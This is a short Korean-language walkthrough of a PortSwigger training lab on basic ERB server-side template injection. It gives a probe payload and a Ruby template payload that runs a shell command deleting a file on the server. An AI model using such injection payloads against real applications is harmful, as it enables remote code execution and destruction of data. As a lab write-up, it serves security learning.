# 기본 서버 측 템플릿 인젝션

- 원문: [Lab](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

메시지 파라미터가 템플릿으로 평가된다(ERB/Ruby). RCE로 파일 삭제.

## 풀이

먼저 `<%= 7*7 %>`로 평가 확인 후:

```
<%= system("rm /home/carlos/morale.txt") %>
```

## 포인트

- plaintext 컨텍스트라 바로 표현식이 평가된다.
